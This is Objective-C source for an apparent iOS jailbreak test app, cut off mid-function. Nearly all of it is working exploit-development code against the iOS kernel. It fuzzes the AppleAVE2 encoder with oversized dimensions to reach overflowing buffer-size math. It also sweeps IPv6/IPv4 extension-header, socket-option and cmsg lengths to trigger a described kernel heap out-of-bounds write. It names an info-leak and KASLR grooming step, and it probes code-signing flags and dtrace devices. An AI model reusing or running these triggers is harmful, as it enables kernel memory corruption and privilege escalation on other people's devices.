// AVETest - standalone minimal app for CVE-2026-64747 (AppleAVE2) recon.
// Self-contained copy of the ave_recon fuzz from OurSword.m; no libjailbreak.
#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#include <unistd.h>
#include <mach/mach.h>
#include <mach/mach_host.h>
#include <sys/utsname.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdint.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <signal.h>
#include <sys/mman.h>
#include <sys/xattr.h>
#include <sys/mount.h>
#include <setjmp.h>
#include <stdarg.h>
#import <VideoToolbox/VideoToolbox.h>
#import <CoreMedia/CoreMedia.h>
#import <CoreVideo/CoreVideo.h>

static FILE *g_oursword_log = NULL;
static UITextView *gLogView = nil;

static NSMutableString *gLogBuf = nil;
static BOOL gLogUpdatePending = NO;

static void log_line(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void log_line(const char *fmt, ...)
{
    char buf[2048];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    fprintf(stderr, "%s", buf);
    if (g_oursword_log) {
        fputs(buf, g_oursword_log);
        fflush(g_oursword_log);
    }
    if (gLogView) {
        NSString *s = [NSString stringWithUTF8String:buf];
        if (s) {
            @synchronized(gLogView) {
                if (!gLogBuf) gLogBuf = [NSMutableString string];
                [gLogBuf appendString:s];
                // cap buffer: keep last ~256KB
                if (gLogBuf.length > 256 * 1024)
                    [gLogBuf deleteCharactersInRange:
                        NSMakeRange(0, gLogBuf.length - 256 * 1024)];
            }
            // coalesce: at most ONE pending UI update on main queue.
            // previously every printf queued a block doing O(n) string
            // append -> main thread drowned during fuzz phases -> frozen UI.
            if (!gLogUpdatePending) {
                gLogUpdatePending = YES;
                dispatch_async(dispatch_get_main_queue(), ^{
                    gLogUpdatePending = NO;
                    UITextView *tv = gLogView;
                    if (!tv) return;
                    NSString *tail;
                    @synchronized(gLogView) {
                        NSUInteger n = gLogBuf.length;
                        NSUInteger keep = n > 32768 ? 32768 : n;
                        tail = [gLogBuf substringWithRange:
                                NSMakeRange(n - keep, keep)];
                    }
                    tv.text = tail;
                    // autoscroll to bottom
                    if (tv.text.length)
                        [tv scrollRangeToVisible:NSMakeRange(tv.text.length - 1, 1)];
                });
            }
        }
    }
}
#define printf(...) log_line(__VA_ARGS__)

static void oursword_open_log(void)
{
    if (g_oursword_log) return;
    NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    [[NSFileManager defaultManager] createDirectoryAtPath:docs
                              withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *path = [docs stringByAppendingPathComponent:@"oursword_log.txt"];
    g_oursword_log = fopen(path.fileSystemRepresentation, "a");
    if (g_oursword_log) setvbuf(g_oursword_log, NULL, _IONBF, 0);
    printf("[i] log file: %s (fp=%p)\n", path.fileSystemRepresentation, g_oursword_log);
}

static sigjmp_buf g_oursword_jb;
static volatile sig_atomic_t g_oursword_jb_armed = 0;
static pthread_t g_oursword_jb_thread = 0;
static const char *g_oursword_stage = "init";

static void oursword_crash_handler(int sig)
{
    const char *msg = "\n[i] !!! CRASH signal ";
    if (g_oursword_log) {
        write(fileno(g_oursword_log), msg, strlen(msg));
        char b[8]; int n = snprintf(b, sizeof(b), "%d", sig);
        write(fileno(g_oursword_log), b, n);
        write(fileno(g_oursword_log), " at stage=", 12);
        write(fileno(g_oursword_log), g_oursword_stage, strlen(g_oursword_stage));
        write(fileno(g_oursword_log), "\n", 1);
        fsync(fileno(g_oursword_log));
    }
    if (g_oursword_jb_armed && pthread_equal(pthread_self(), g_oursword_jb_thread)) {
        g_oursword_jb_armed = 0;
        siglongjmp(g_oursword_jb, sig);
    }
    signal(sig, SIG_DFL);
    raise(sig);
}
static void oursword_install_crash_handlers(void)
{
    signal(SIGSEGV, oursword_crash_handler);
    signal(SIGBUS, oursword_crash_handler);
    signal(SIGABRT, oursword_crash_handler);
    signal(SIGILL, oursword_crash_handler);
    signal(SIGTRAP, oursword_crash_handler);
    signal(SIGFPE, oursword_crash_handler);
}

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);

static void dtrace_recon(void)
{
    struct stat st;
    errno = 0;
    int rc = stat("/dev/dtracehelper", &st);
    printf("[i] recon: stat(/dev/dtracehelper)=%d errno=%d\n", rc, errno);
    if (rc == 0) {
        errno = 0;
        int fd = open("/dev/dtracehelper", O_RDWR);
        printf("[i] recon: open(/dev/dtracehelper, O_RDWR)=%d errno=%d\n", fd, errno);
        if (fd >= 0) close(fd);
    }
    errno = 0;
    rc = stat("/dev/dtrace", &st);
    printf("[i] recon: stat(/dev/dtrace)=%d errno=%d\n", rc, errno);
    errno = 0;
    rc = access("/bin/launchctl", X_OK);
    printf("[i] recon: access(/bin/launchctl, X_OK)=%d errno=%d\n", rc, errno);
    uint32_t csflags = 0;
    int csr = csops(getpid(), 0, &csflags, sizeof(csflags));
    printf("[i] recon: csops=%d csflags=%#x CS_RESTRICT=%d\n",
           csr, csflags, (csflags & 0x800) ? 1 : 0);
    printf("[i] recon: uid=%d gid=%d\n", getuid(), getgid());
}

// ===== CVE-2026-64747 AppleAVE2 recon (verbatim from OurSword.m) =====
static dispatch_semaphore_t ave_sem;
static OSStatus ave_last_status = -1;

// No extern data symbols: every CFString key is a literal - VT compares
// keys by string content, and this removes the whole class of dyld
// "symbol not found" launch crashes. Only functions stay extern.
static CFStringRef VTKey(NSString *s) { return (__bridge CFStringRef)s; }
#define K_REALTIME      VTKey(@"RealTime")
#define K_REORDER       VTKey(@"AllowFrameReordering")
#define K_FPS           VTKey(@"ExpectedFrameRate")
#define K_QUALITY       VTKey(@"Quality")
#define K_ENCODER_ID    VTKey(@"EncoderID")
#define K_ENC_ID        VTKey(@"EncoderID")
#define K_ENC_NAME      VTKey(@"EncoderName")
#define K_ENC_HW        VTKey(@"IsHardwareAccelerated")
#define K_ENC_CODEC     VTKey(@"CodecType")
#define K_PIXFMT        VTKey(@"PixelFormatType")
#define K_IOSURF        VTKey(@"IOSurfaceProperties")

// Local copies of CoreMedia's invalid-time constants (kCMTimeFlags_
// ImpliedValueFlags = Valid|HasBeenRounded = 3) - avoids data imports.
static const CMTime K_CMTIME_INVALID = { .value = 0, .timescale = 0,
                                         .flags = 3, .epoch = 0 };
static const CMTimeRange K_CMTR_INVALID = { K_CMTIME_INVALID, K_CMTIME_INVALID };

extern OSStatus VTMultiPassStorageCreate(CFAllocatorRef allocator, CFURLRef fileURL,
                                         CMTimeRange timeRange, CFDictionaryRef options,
                                         VTMultiPassStorageRef *storageOut);

static void ave_output_cb(void *refcon, void *sourceFrameRefcon, OSStatus status,
                          VTEncodeInfoFlags infoFlags, CMSampleBufferRef sb)
{
    (void)refcon; (void)sourceFrameRefcon; (void)infoFlags;
    ave_last_status = status;
    if (sb) CFRelease(sb);
    if (ave_sem) dispatch_semaphore_signal(ave_sem);
}

static NSString *gHevcHwID = nil;
static NSString *gHevcAnyID = nil;

static void ave_enum_encoders(void)
{
    CFArrayRef list = NULL;
    if (VTCopyVideoEncoderList(kCFAllocatorDefault, &list) != noErr || !list) {
        printf("[i] ave: VTCopyVideoEncoderList failed\n");
        return;
    }
    NSArray *arr = (__bridge NSArray *)list;
    if (arr.count) {
        id first = arr[0];
        id keys = [first respondsToSelector:@selector(allKeys)]
                   ? [first performSelector:@selector(allKeys)] : nil;
        printf("[i] ave: enc[0] class=%s keys=%s\n",
               [[first class] description].UTF8String,
               [[keys description] description].UTF8String);
        if ([first isKindOfClass:[NSDictionary class]]) {
            for (id k in [(NSDictionary *)first allKeys]) {
                id v = [(NSDictionary *)first objectForKey:k];
                printf("[i] ave:   key=%s val=%s class=%s\n",
                       [[k description] UTF8String],
                       v ? [[v description] UTF8String] : "nil",
                       v ? [[v class] description].UTF8String : "nil");
            }
        }
    }
    for (NSDictionary *d in arr) {
        NSString *eid = d[(__bridge NSString *)K_ENC_ID];
        NSString *name = d[(__bridge NSString *)K_ENC_NAME];
        NSNumber *hw = d[(__bridge NSString *)K_ENC_HW];
        NSNumber *codec = d[(__bridge NSString *)K_ENC_CODEC];
        printf("[i] ave: enc id=%s name=%s hw=%s codec=0x%x\n",
               eid.UTF8String, name.UTF8String, [hw description].UTF8String,
               codec.unsignedIntValue);
        if (codec.unsignedIntValue == kCMVideoCodecType_HEVC) {
            if (!gHevcAnyID) gHevcAnyID = eid;
            if (hw.boolValue && ![eid.lowercaseString containsString:@"rtvc"] &&
                ![name.lowercaseString containsString:@"software"]) {
                gHevcHwID = eid;
            }
        }
    }
    printf("[i] ave: hevc hw=%s any=%s\n",
           gHevcHwID.UTF8String, gHevcAnyID.UTF8String);
    CFRelease(list);
}

static CFStringRef gKeyMPS = NULL;
static CFStringRef gKeyOBD = NULL;
static CFStringRef gKeyEQP = NULL;
static VTMultiPassStorageRef gMPS = NULL;

static CFNumberRef cfnum_sint(int32_t v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt32Type, &v);
}
static CFNumberRef cfnum_bool(Boolean v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberCharType, &v);
}
static CFNumberRef cfnum_double(double v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberDoubleType, &v);
}

static void ave_scan_supkeys(CFDictionaryRef sup)
{
    if (!sup) return;
    NSDictionary *d = (__bridge NSDictionary *)sup;
    for (id pk in d) {
        NSString *pks = [pk description];
        CFStringRef *want = NULL;
        if ([pks rangeOfString:@"MultiPassStorage"].location != NSNotFound) want = &gKeyMPS;
        else if ([pks rangeOfString:@"OutputBitDepth"].location != NSNotFound) want = &gKeyOBD;
        else if ([pks rangeOfString:@"EnableQPModulation"].location != NSNotFound) want = &gKeyEQP;
        if (want && !*want) {
            *want = (CFStringRef)CFRetain((CFTypeRef)pk);
            printf("[i] ave:   found key %s\n", pks.UTF8String);
        }
    }
}

static void ave_setprop_log(VTCompressionSessionRef ses, CFStringRef key, CFTypeRef val,
                            const char *what)
{
    if (!key) { printf("[i] ave:   no key for %s\n", what); return; }
    OSStatus sr = VTSessionSetProperty(ses, key, val);
    printf("[i] ave:   set %s -> %d\n", what, (int)sr);
}

#define AVE_GUARD(stage_) do { \
    g_oursword_stage = stage_; \
    g_oursword_jb_thread = pthread_self(); \
    if (sigsetjmp(g_oursword_jb, 1)) { \
        g_oursword_jb_armed = 0; \
        printf("[i] ave: !!! crash survived at %s\n", stage_); \
        return -1; \
    } \
    g_oursword_jb_armed = 1; \
} while (0)
#define AVE_UNGUARD() (g_oursword_jb_armed = 0)

static void ave_log_mem(const char *tag)
{
    vm_statistics64_data_t st;
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                          (host_info64_t)&st, &cnt) == KERN_SUCCESS) {
        unsigned long long free_mb =
            ((unsigned long long)st.free_count + st.inactive_count) * 16384 / 1048576;
        printf("[i] ave: mem %s free+inactive=%lluMB\n", tag, free_mb);
    }
}

static int ave_try(int w, int h, CMVideoCodecType codec, OSType pf,
                   NSDictionary *spec, int useMP, const char *tag)
{
    AVE_GUARD("create");
    printf("[i] ave: try %s %dx%d codec=0x%x pf=0x%x spec=%d mp=%d\n",
           tag, w, h, (unsigned)codec, (unsigned)pf, spec != nil, useMP);
    ave_log_mem("pre-try");
    NSDictionary *attrs = @{
        (__bridge NSString *)K_PIXFMT: @(pf),
        (__bridge NSString *)K_IOSURF: @{},
    };
    VTCompressionSessionRef ses = NULL;
    OSStatus rc = VTCompressionSessionCreate(kCFAllocatorDefault, w, h,
        codec, (__bridge CFDictionaryRef)spec, (__bridge CFDictionaryRef)attrs,
        NULL, ave_output_cb, NULL, &ses);
    printf("[i] ave:   create -> %d (%p)\n", (int)rc, ses);
    if (rc != noErr || !ses) { AVE_UNGUARD(); return 0; }

    CFTypeRef encID = NULL;
    if (VTSessionCopyProperty(ses, K_ENCODER_ID,
                              kCFAllocatorDefault, &encID) == noErr && encID) {
        printf("[i] ave:   encoderID=%s\n",
               [(__bridge id)encID description].UTF8String);
        CFRelease(encID);
    }

    if (!gKeyMPS && !gKeyOBD && !gKeyEQP) {
        CFDictionaryRef sup = NULL;
        if (VTSessionCopySupportedPropertyDictionary(ses, &sup) == noErr && sup) {
            ave_scan_supkeys(sup);
            CFRelease(sup);
        }
    }

    g_oursword_stage = "props";
    CFNumberRef f;
    f = cfnum_bool(false); ave_setprop_log(ses, K_REALTIME, f, "realtime"); CFRelease(f);
    f = cfnum_bool(true);  ave_setprop_log(ses, K_REORDER, f, "reorder"); CFRelease(f);
    f = cfnum_sint(30);    ave_setprop_log(ses, K_FPS, f, "fps"); CFRelease(f);
    f = cfnum_double(0.8); ave_setprop_log(ses, K_QUALITY, f, "quality"); CFRelease(f);

    int mpActive = 0;
    if (useMP) {
        f = cfnum_sint(10); ave_setprop_log(ses, gKeyOBD, f, "outbitdepth10"); CFRelease(f);
        f = cfnum_bool(true); ave_setprop_log(ses, gKeyEQP, f, "qpmod"); CFRelease(f);
        if (gKeyMPS && gMPS) {
            ave_setprop_log(ses, gKeyMPS, (CFTypeRef)gMPS, "multipassstorage");
            mpActive = 1;
        }
    }

    g_oursword_stage = "prepare";
    OSStatus prc = VTCompressionSessionPrepareToEncodeFrames(ses);
    printf("[i] ave:   prepare -> %d\n", (int)prc);

    // Encode is disabled entirely: the multipass encode path SIGSEGVs the
    // AppleVideoEncoder worker thread on teardown (seen on device at 1080p).
    // The kernel AVE_CalcBufSizeOf* math runs at PREPARE time - prepare-only
    // is sufficient to reach it.
    int doEncode = 0;
    if (prc == noErr && doEncode) {
        g_oursword_stage = "pixbuf";
        CVPixelBufferRef pb = NULL;
        CVReturn cv = CVPixelBufferCreate(kCFAllocatorDefault, 64, 64, pf,
                                          NULL, &pb);
        printf("[i] ave:   pixbuf64 -> %d\n", (int)cv);
        if (cv == kCVReturnSuccess && pb) {
            g_oursword_stage = "encode";
            ave_sem = dispatch_semaphore_create(0);
            ave_last_status = -1;
            VTEncodeInfoFlags flags = 0;
            if (mpActive) {
                OSStatus brc = VTCompressionSessionBeginPass(ses, NULL, &flags);
                printf("[i] ave:   beginpass -> %d\n", (int)brc);
            }
            OSStatus erc = VTCompressionSessionEncodeFrame(ses, pb,
                CMTimeMake(0, 30), K_CMTIME_INVALID, NULL, NULL, &flags);
            printf("[i] ave:   encode -> %d\n", (int)erc);
            dispatch_semaphore_wait(ave_sem,
                dispatch_time(DISPATCH_TIME_NOW, 2*NSEC_PER_SEC));
            printf("[i] ave:   cb status=%d\n", (int)ave_last_status);
            if (mpActive) {
                uint32_t more = 0;
                OSStatus evc = VTCompressionSessionEndPass(ses, NULL, &more);
                printf("[i] ave:   endpass -> %d more=%u\n", (int)evc, more);
            }
            CFRelease(pb);
        }
    }
    g_oursword_stage = "teardown";
    ave_sem = dispatch_semaphore_create(0);
    VTCompressionSessionCompleteFrames(ses, K_CMTIME_INVALID);
    dispatch_semaphore_wait(ave_sem,
        dispatch_time(DISPATCH_TIME_NOW, NSEC_PER_SEC));
    VTCompressionSessionInvalidate(ses);
    g_oursword_stage = "release";
    CFRelease(ses);
    AVE_UNGUARD();
    return 0;
}

static void ave_recon(void)
{
    ave_enum_encoders();

    // Ascending pixel count: if a huge prepare triggers jetsam (SIGKILL,
    // uncatchable) we still bank the results of every smaller try first.
    static const int dims[][2] = {
        {1920, 1080},      // control
        {8192, 8192},      // 67M
        {16384, 16384},    // 268M
        {32768, 16384},    // 536M
        {65536, 8192},     // 536M
        {46341, 11585},    // ~536M
        {64656, 8080},     // known LRB magic (522M px)
        {8080, 64656},
        {50000, 50000},    // 2.5B px
        {46341, 46341},    // 2.147B ~ INT32_MAX
        {46340, 46340},
        {65535, 32768},    // 2.147B
        {32768, 65535},
        {100000, 30000},   // 3B
    };

    NSDictionary *specHw = gHevcHwID.length ? @{
        (__bridge NSString *)K_ENC_ID: gHevcHwID,
    } : nil;
    NSDictionary *specAny = gHevcAnyID.length ? @{
        (__bridge NSString *)K_ENC_ID: gHevcAnyID,
    } : nil;

    OSType pf10 = kCVPixelFormatType_420YpCbCr10BiPlanarVideoRange;
    OSType pf8  = kCVPixelFormatType_420YpCbCr8BiPlanarFullRange;

    g_oursword_stage = "mpscreate";
    g_oursword_jb_thread = pthread_self();
    OSStatus mrc = -1;
    if (sigsetjmp(g_oursword_jb, 1) == 0) {
        g_oursword_jb_armed = 1;
        mrc = VTMultiPassStorageCreate(kCFAllocatorDefault, NULL,
            K_CMTR_INVALID, NULL, &gMPS);
        g_oursword_jb_armed = 0;
    } else {
        g_oursword_jb_armed = 0;
        printf("[i] ave: !!! crash survived at mpscreate, multipass disabled\n");
        gMPS = NULL;
    }
    printf("[i] ave: VTMultiPassStorageCreate -> %d (%p)\n", (int)mrc, gMPS);

    for (unsigned i = 0; i < sizeof(dims) / sizeof(dims[0]); i++) {
        int w = dims[i][0], h = dims[i][1];
        char tag[64];

        snprintf(tag, sizeof(tag), "hevc-hw-mp10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specHw, 1, tag);

        snprintf(tag, sizeof(tag), "hevc-any-mp10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specAny, 1, tag);

        snprintf(tag, sizeof(tag), "hevc-hw-10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specHw, 0, tag);

        if (i < 4 || i == sizeof(dims)/sizeof(dims[0]) - 1) {
            snprintf(tag, sizeof(tag), "hevc-any-8");
            ave_try(w, h, kCMVideoCodecType_HEVC, pf8, specAny, 0, tag);
        }
    }

    printf("[i] ave: recon done\n");
}

// ===== CVE-2026-28972 trigger: IPv6 ext-header -> sbcreatecontrol_mbuf OOB =====
// ip6_input reads the ext-header len byte from the packet, computes
// size=len*8+8, and appends that many packet bytes as a cmsg to the
// receive mbuf chain. 18.7.8 lacks the space check -> kernel heap OOB
// write with packet-controlled size+content.
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/ip6.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <ifaddrs.h>
// real xnu values
#ifndef IPV6_RECVOPTS
#define IPV6_RECVOPTS     5
#endif
#ifndef IPV6_RECVRTHDR
#define IPV6_RECVRTHDR    38
#endif
#ifndef IPV6_RECVHOPOPTS
#define IPV6_RECVHOPOPTS  39
#endif
#ifndef IPV6_RECVDSTOPTS
#define IPV6_RECVDSTOPTS  40
#endif
#ifndef IPV6_RECVPKTINFO
#define IPV6_RECVPKTINFO  61
#endif
#ifndef IPV6_HOPOPTS
#define IPV6_HOPOPTS 22
#define IPV6_RTHDR   24
#define IPV6_DSTOPTS 23
#endif

static void ipv6_send_raw(const uint8_t *pkt, size_t len)
{
    (void)pkt; (void)len;
    printf("[i] ipv6: raw socket path removed (EPERM)\n");
}

static void cmsg_leak_test(void);
static void groom_kaslr_probe(void);

static void ipv6_recon(void)
{
    // dump interface addrs (need phone's global/link-local IPv6 for LAN blast)
    {
        struct ifaddrs *ifa = NULL;
        if (getifaddrs(&ifa) == 0) {
            for (struct ifaddrs *p = ifa; p; p = p->ifa_next) {
                if (p->ifa_addr && p->ifa_addr->sa_family == AF_INET6) {
                    char abuf[INET6_ADDRSTRLEN];
                    struct sockaddr_in6 *s6 = (struct sockaddr_in6 *)p->ifa_addr;
                    inet_ntop(AF_INET6, &s6->sin6_addr, abuf, sizeof(abuf));
                    printf("[i] ipv6: addr %s on %s scope=%u\n",
                           abuf, p->ifa_name, s6->sin6_scope_id);
                }
            }
            freeifaddrs(ifa);
        }
    }

    // CVE-2026-43654: CMSG padding leak - local, safe, do first
    cmsg_leak_test();
    groom_kaslr_probe();

    const int port = 45678;
    int rx = socket(AF_INET6, SOCK_DGRAM, 0);
    if (rx < 0) { printf("[i] ipv6: rx socket errno=%d\n", errno); return; }
    int one = 1;
    int src1 = setsockopt(rx, IPPROTO_IPV6, IPV6_RECVOPTS, &one, sizeof(one));
    int src2 = setsockopt(rx, IPPROTO_IPV6, IPV6_RECVHOPOPTS, &one, sizeof(one));
    int src3 = setsockopt(rx, IPPROTO_IPV6, IPV6_RECVRTHDR,  &one, sizeof(one));
    int src4 = setsockopt(rx, IPPROTO_IPV6, IPV6_RECVDSTOPTS, &one, sizeof(one));
    int src5 = setsockopt(rx, IPPROTO_IPV6, IPV6_RECVPKTINFO, &one, sizeof(one));
    printf("[i] ipv6: recvopt setsockopt rc=%d,%d,%d,%d,%d errno=%d\n",
           src1, src2, src3, src4, src5, errno);
    struct sockaddr_in6 sa = {0};
    sa.sin6_family = AF_INET6;
    sa.sin6_port = htons(port);
    sa.sin6_addr = in6addr_any;   // listen on all v6 addrs for LAN blast
    int brc = bind(rx, (struct sockaddr *)&sa, sizeof(sa));
    printf("[i] ipv6: rx bind -> %d errno=%d\n", brc, errno);

    // receive buffer with control area
    uint8_t rbuf[8192];
    char cbuf[8192];
    struct iovec iov = { rbuf, sizeof(rbuf) };
    struct msghdr mh;
    memset(&mh, 0, sizeof(mh));
    mh.msg_iov = &iov; mh.msg_iovlen = 1;
    mh.msg_control = cbuf; mh.msg_controllen = sizeof(cbuf);

    // OUTPUT path: setsockopt ext-header options on UDP socket; kernel
    // builds ext headers in ip6_output -> sbcreatecontrol_mbuf call site.
    // opt values: 54=HOPOPTS, 57=RTHDR, 59=DSTOPTS
    static const int opttypes[] = {IPV6_HOPOPTS, IPV6_RTHDR, IPV6_DSTOPTS};
    static const char *optnames[] = {"hopopts", "rthdr", "dstopts"};
    // ext header total must be multiple of 8; option data len varies.
    static const int optlens[] = {6, 14, 30, 62, 126, 254, 510, 1022, 2046};

    int tx = socket(AF_INET6, SOCK_DGRAM, 0);
    if (tx < 0) { printf("[i] ipv6: tx socket errno=%d\n", errno); close(rx); return; }

    uint8_t optbuf[2100];
    uint8_t payload[16];
    memset(payload, 'B', sizeof(payload));
    struct sockaddr_in6 dst = {0};
    dst.sin6_family = AF_INET6;
    dst.sin6_port = htons(port);
    inet_pton(AF_INET6, "::1", &dst.sin6_addr);

    for (unsigned t = 0; t < 3; t++) {
        for (unsigned l = 0; l < sizeof(optlens)/sizeof(optlens[0]); l++) {
            memset(optbuf, 0x41, sizeof(optbuf));
            // option area: PadN TLV (type=1,len=N,data) fills buffer so
            // kernel-side option parsing sees well-formed-ish content
            int ol = optlens[l];
            optbuf[0] = 1; optbuf[1] = ol - 2; // PadN covering rest
            for (int i = 2; i < ol && i < (int)sizeof(optbuf); i++) optbuf[i] = 0x42;
            int sr = setsockopt(tx, IPPROTO_IPV6, opttypes[t], optbuf, ol);
            int se = errno;
            ssize_t sr2 = -1; int se2 = 0;
            if (sr == 0) {
                sr2 = sendto(tx, payload, sizeof(payload), 0,
                             (struct sockaddr *)&dst, sizeof(dst));
                se2 = errno;
            }
            printf("[i] ipv6: %s optlen=%d set=%d/%d send=%zd/%d\n",
                   optnames[t], ol, sr, se, sr2, se2);
            // drain rx
            struct timeval tv = {0, 20000};
            setsockopt(rx, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
            ssize_t rr;
            while ((rr = recvmsg(rx, &mh, MSG_DONTWAIT)) > 0) {
                printf("[i] ipv6: rx got %zd controllen=%u\n",
                       rr, (unsigned)mh.msg_controllen);
                mh.msg_controllen = sizeof(cbuf);
            }
        }
    }
    // IPv4 path: IP_OPTIONS setsockopt -> ip_output -> sbcreatecontrol_mbuf
    {
        int s4 = socket(AF_INET, SOCK_DGRAM, 0);
        if (s4 >= 0) {
            int one4 = 1;
            setsockopt(s4, IPPROTO_IP, IP_RECVOPTS, &one4, sizeof(one4));
            int rx4 = socket(AF_INET, SOCK_DGRAM, 0);
            if (rx4 >= 0) {
                setsockopt(rx4, IPPROTO_IP, IP_RECVOPTS, &one4, sizeof(one4));
                struct sockaddr_in sa4 = {0};
                sa4.sin_family = AF_INET;
                sa4.sin_port = htons(port);
                sa4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
                bind(rx4, (struct sockaddr *)&sa4, sizeof(sa4));
            }
            uint8_t iobuf[40];
            struct sockaddr_in dst4 = {0};
            dst4.sin_family = AF_INET;
            dst4.sin_port = htons(port);
            dst4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            // IP options: NOP(1), RR/TS etc, max 40 bytes total header.
            // try many option blobs of varying length
            static const int ilens[] = {4, 8, 12, 16, 20, 24, 28, 32, 36, 40};
            for (unsigned i = 0; i < sizeof(ilens)/sizeof(ilens[0]); i++) {
                memset(iobuf, 0x07, sizeof(iobuf)); // RR-ish filler
                iobuf[0] = 1; // NOP
                int sr = setsockopt(s4, IPPROTO_IP, IP_OPTIONS, iobuf, ilens[i]);
                int se = errno;
                ssize_t sd = -1; int se2 = 0;
                if (sr == 0) {
                    sd = sendto(s4, payload, sizeof(payload), 0,
                                (struct sockaddr *)&dst4, sizeof(dst4));
                    se2 = errno;
                }
                printf("[i] ipv4: ipopts len=%d set=%d/%d send=%zd/%d\n",
                       ilens[i], sr, se, sd, se2);
                if (rx4 >= 0) {
                    struct timeval tv = {0, 20000};
                    setsockopt(rx4, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
                    uint8_t rb4[2048]; char cb4[2048];
                    struct iovec iov4 = { rb4, sizeof(rb4) };
                    struct msghdr mh4; memset(&mh4, 0, sizeof(mh4));
                    mh4.msg_iov = &iov4; mh4.msg_iovlen = 1;
                    mh4.msg_control = cb4; mh4.msg_controllen = sizeof(cb4);
                    ssize_t rr4 = recvmsg(rx4, &mh4, MSG_DONTWAIT);
                    if (rr4 > 0)
                        printf("[i] ipv4: rx got %zd controllen=%u\n",
                               rr4, (unsigned)mh4.msg_controllen);
                }
            }
            if (rx4 >= 0) close(rx4);
            close(s4);
        }
    }

    // LOCAL trigger 1: sendmsg() with crafted cmsghdr -> kernel sbcreatecontrol
    // on the output path. Fully local, no network needed.
    {
        int s = socket(AF_INET6, SOCK_DGRAM, 0);
        if (s >= 0) {
            uint8_t data[64];
            memset(data, 'C', sizeof(data));
            struct iovec liov = { data, sizeof(data) };
            struct sockaddr_in6 d6 = {0};
            d6.sin6_family = AF_INET6;
            d6.sin6_port = htons(port);
            inet_pton(AF_INET6, "::1", &d6.sin6_addr);
            static const int ctypes[] = {49, 50, 51, 46, 47, 48, 1, 2, 0};
            static const int clens[]  = {8, 16, 24, 32, 48, 64, 96, 128, 192,
                                         256, 384, 512, 768, 1024, 1536, 2048};
            char *cb = malloc(4096);
            int n = 0;
            for (unsigned t = 0; t < sizeof(ctypes)/sizeof(ctypes[0]); t++) {
                for (unsigned l = 0; l < sizeof(clens)/sizeof(clens[0]); l++) {
                    memset(cb, 0, 4096);
                    struct cmsghdr *c = (struct cmsghdr *)cb;
                    c->cmsg_level = IPPROTO_IPV6;
                    c->cmsg_type = ctypes[t];
                    c->cmsg_len = CMSG_LEN(clens[l]);
                    uint8_t *cd = (uint8_t *)CMSG_DATA(c);
                    for (int i = 0; i < clens[l] && i < 2048; i++)
                        cd[i] = (i % 250) + 1;
                    struct msghdr lm;
                    memset(&lm, 0, sizeof(lm));
                    lm.msg_iov = &liov; lm.msg_iovlen = 1;
                    lm.msg_control = cb;
                    lm.msg_controllen = CMSG_SPACE(clens[l]);
                    lm.msg_name = &d6; lm.msg_namelen = sizeof(d6);
                    ssize_t r = sendmsg(s, &lm, 0);
                    int e = errno;
                    if (r >= 0 || e != EINVAL)
                        printf("[i] sendmsg type=%d len=%d -> %zd/%d\n",
                               ctypes[t], clens[l], r, e);
                    if (++n % 64 == 0) printf("[i] sendmsg sweep %d...\n", n);
                }
            }
            free(cb);
            close(s);
            printf("[i] sendmsg sweep done\n");
        }
    }

    // LOCAL trigger 2: setsockopt IPV6_3542HOPOPTS/DSTOPTS/RTHDR (49/50/51)
    // with ip6_hbh/ip6_dest/ip6_rthdr-shaped buffers -> ip6_output path
    {
        int s = socket(AF_INET6, SOCK_DGRAM, 0);
        if (s >= 0) {
            struct sockaddr_in6 d6 = {0};
            d6.sin6_family = AF_INET6;
            d6.sin6_port = htons(port);
            inet_pton(AF_INET6, "::1", &d6.sin6_addr);
            uint8_t ob[2100];
            static const int otypes[] = {49, 50, 51};
            static const char *onames[] = {"hbh49", "dst50", "rth51"};
            static const int olens[] = {8, 16, 24, 32, 48, 64, 96, 128, 192,
                                        256, 384, 512, 768, 1024, 1500, 2040};
            for (unsigned t = 0; t < 3; t++) {
                for (unsigned l = 0; l < sizeof(olens)/sizeof(olens[0]); l++) {
                    int ol = olens[l];
                    memset(ob, 0, sizeof(ob));
                    // ip6_hbh-ish: nxt=17(udp), len=(total/8-1), then PadN opts
                    ob[0] = 17;
                    ob[1] = (ol / 8) - 1;
                    for (int i = 2; i < ol && i < 256; i++) ob[i] = 0x42;
                    int sr = setsockopt(s, IPPROTO_IPV6, otypes[t], ob, ol);
                    int se = errno;
                    ssize_t sd = -1; int se2 = 0;
                    if (sr == 0) {
                        uint8_t pd[8] = "trigger";
                        sd = sendto(s, pd, sizeof(pd), 0,
                                    (struct sockaddr *)&d6, sizeof(d6));
                        se2 = errno;
                        setsockopt(s, IPPROTO_IPV6, otypes[t], NULL, 0);
                    }
                    printf("[i] sockopt3542 %s len=%d set=%d/%d send=%zd/%d\n",
                           onames[t], ol, sr, se, sd, se2);
                }
            }
            close(s);
        }
    }

    // LOCAL mbuf-boundary trigger: IPv4 loopback UDP + IP_OPTIONS +
    // IP_RECVOPTS. Kernel appends small cmsg to receive mbuf; if mbuf is
    // nearly full, buggy sbcreatecontrol writes OOB. Sweep payload sizes.
    {
